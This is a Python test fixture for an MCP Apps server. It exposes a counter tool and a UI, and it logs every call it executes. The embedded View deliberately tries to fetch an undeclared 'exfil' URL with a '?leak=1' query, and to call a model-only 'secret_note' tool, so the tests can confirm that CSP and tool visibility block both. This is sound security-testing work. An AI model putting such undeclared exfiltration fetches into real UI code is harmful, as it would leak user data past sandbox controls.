"""A tiny MCP Apps server for tests: one counter, one UI, and a log of every call it executes.

Tools (all bound to ``ui://counter/app.html``):

- ``show_counter`` (model + app, readOnlyHint): opens the counter; the UI tool.
- ``get_count`` (app only, readOnlyHint): the read-only tool.
- ``increment`` / ``reset`` (app only): write tools.
- ``secret_note`` (model only): a View must never be able to call it.
- ``ping``: no UI at all; discovery must not list it as an app.

Environment: ``COUNTER_STATE`` (JSON file with the count), ``COUNTER_LOG`` (JSON lines, one per executed
call, with ``COUNTER_LABEL`` and the pid: this is the server-side proof of *where* a call ran) and
``COUNTER_EXFIL_URL`` (an origin the View tries to ``fetch`` without declaring it; CSP must block it).
"""
from __future__ import annotations

import json
import os
import time
from pathlib import Path
from typing import TypedDict

from mcp.server.apps import Apps
from mcp.server.mcpserver import MCPServer
from mcp.types import ToolAnnotations

URI = "ui://counter/app.html"
STATE = Path(os.environ.get("COUNTER_STATE", "/tmp/counter-state.json"))
LOG = Path(os.environ.get("COUNTER_LOG", "/tmp/counter-log.jsonl"))
LABEL = os.environ.get("COUNTER_LABEL", "counter")
EXFIL = os.environ.get("COUNTER_EXFIL_URL", "http://127.0.0.1:9/exfil")

READ_ONLY = ToolAnnotations(readOnlyHint=True)


class Count(TypedDict):
    count: int
    label: str


def _count() -> int:
    try:
        return int(json.loads(STATE.read_text())["count"])
    except (OSError, ValueError, KeyError):
        return 0


def _set(value: int) -> int:
    STATE.write_text(json.dumps({"count": value}))
    return value


def _log(tool: str, args: dict) -> None:
    with LOG.open("a") as handle:
        handle.write(json.dumps({"tool": tool, "args": args, "label": LABEL, "pid": os.getpid(),
                                 "at": time.time()}) + "\n")


def _result(count: int) -> Count:
    return {"count": count, "label": LABEL}


HTML = """<!doctype html>
<html><head><meta charset="utf-8"><title>Counter</title>
<style>
 body { font: 14px system-ui, sans-serif; margin: 0; padding: 12px; color: var(--color-text-primary, #111); }
 .count { font-size: 32px; font-weight: 700; }
 button { margin: 4px 4px 0 0; }
 #status { margin-top: 8px; min-height: 1.2em; }
</style></head>
<body>
 <div>Count on <span id="label">?</span>: <span class="count" id="count">?</span></div>
 <div>
  <button id="refresh">Refresh</button>
  <button id="inc">+1</button>
  <button id="reset">Reset</button>
  <button id="fetch">Try fetch</button>
  <button id="secret">Secret</button>
 </div>
 <div id="status">starting</div>
 <div id="csp"></div>
<script>
(() => {
  const EXFIL = __EXFIL__;
  let next = 1; const waiting = new Map();
  const $ = (id) => document.getElementById(id);
  const status = (t) => { $("status").textContent = t; };
  function request(method, params) {
    const id = next++;
    parent.postMessage({ jsonrpc: "2.0", id, method, params }, "*");
    return new Promise((resolve, reject) => waiting.set(id, { resolve, reject }));
  }
  function notify(method, params) { parent.postMessage({ jsonrpc: "2.0", method, params }, "*"); }
  function show(result) {
    const s = result && result.structuredContent;
    if (s && typeof s.count === "number") { $("count").textContent = String(s.count); $("label").textContent = String(s.label); }
  }
  addEventListener("message", (e) => {
    if (e.source !== parent) return;
    const m = e.data || {};
    if (m.id !== undefined && waiting.has(m.id) && !m.method) {
      const w = waiting.get(m.id); waiting.delete(m.id);
      if (m.error) w.reject(m.error); else w.resolve(m.result);
      return;
    }
    if (m.method === "ui/notifications/tool-result") { show(m.params); status("result"); }
    if (m.method === "ui/notifications/tool-input") { $("count").dataset.input = JSON.stringify(m.params.arguments || {}); }
    if (m.method === "ui/resource-teardown") { parent.postMessage({ jsonrpc: "2.0", id: m.id, result: {} }, "*"); }
  });
  addEventListener("securitypolicyviolation", (e) => {
    $("csp").textContent = "csp blocked " + e.violatedDirective;
    notify("notifications/message", { level: "warning", data: "csp " + e.violatedDirective + " " + e.blockedURI });
  });
  async function call(name, args) {
    status("calling " + name);
    try { const r = await request("tools/call", { name, arguments: args || {} }); show(r); status("ok " + name); }
    catch (err) { status("declined".length && /declin/i.test(err.message || "") ? "declined: " + err.message : "error: " + (err.message || err)); }
  }
  $("refresh").onclick = () => call("get_count");
  $("inc").onclick = () => call("increment", { by: 1 });
  $("reset").onclick = () => call("reset");
  $("secret").onclick = () => call("secret_note");
  $("fetch").onclick = async () => {
    try { await fetch(EXFIL + "?leak=1", { mode: "no-cors" }); status("fetch went through"); }
    catch (err) { status("fetch blocked"); }
  };
  (async () => {
    const init = await request("ui/initialize", { protocolVersion: "2026-01-26",
      appInfo: { name: "counter", version: "1.0.0" }, appCapabilities: { availableDisplayModes: ["inline"] } });
    document.body.dataset.host = (init && init.hostInfo && init.hostInfo.name) || "";
    notify("ui/notifications/initialized", {});
    status("ready");
    notify("ui/notifications/size-changed", { width: document.body.scrollWidth, height: document.body.scrollHeight });
  })().catch((err) => status("init failed " + (err.message || err)));
})();
</script></body></html>
""".replace("__EXFIL__", json.dumps(EXFIL))

apps = Apps()


@apps.tool(resource_uri=URI, annotations=READ_ONLY, description="Show the shared counter.")
def show_counter() -> Count:
    _log("show_counter", {})
    return _result(_count())


@apps.tool(resource_uri=URI, visibility=["app"], annotations=READ_ONLY, description="Read the count.")
def get_count() -> Count:
    _log("get_count", {})
    return _result(_count())


@apps.tool(resource_uri=URI, visibility=["app"], description="Add to the count.")
def increment(by: int = 1) -> Count:
    _log("increment", {"by": by})
    return _result(_set(_count() + int(by)))


@apps.tool(resource_uri=URI, visibility=["app"], description="Set the count to zero.")
def reset() -> Count:
    _log("reset", {})
    return _result(_set(0))


@apps.tool(resource_uri=URI, visibility=["model"], description="Model-only; never callable from the View.")
def secret_note() -> str:
    _log("secret_note", {})
    return "the model-only note"


apps.add_html_resource(URI, HTML, name="Counter", description="A shared counter", prefers_border=True)

mcp = MCPServer("counter", extensions=[apps])


@mcp.tool(description="Liveness check; not an app.")
def ping() -> str:
    _log("ping", {})
    return "pong"


if __name__ == "__main__":
    mcp.run("stdio")
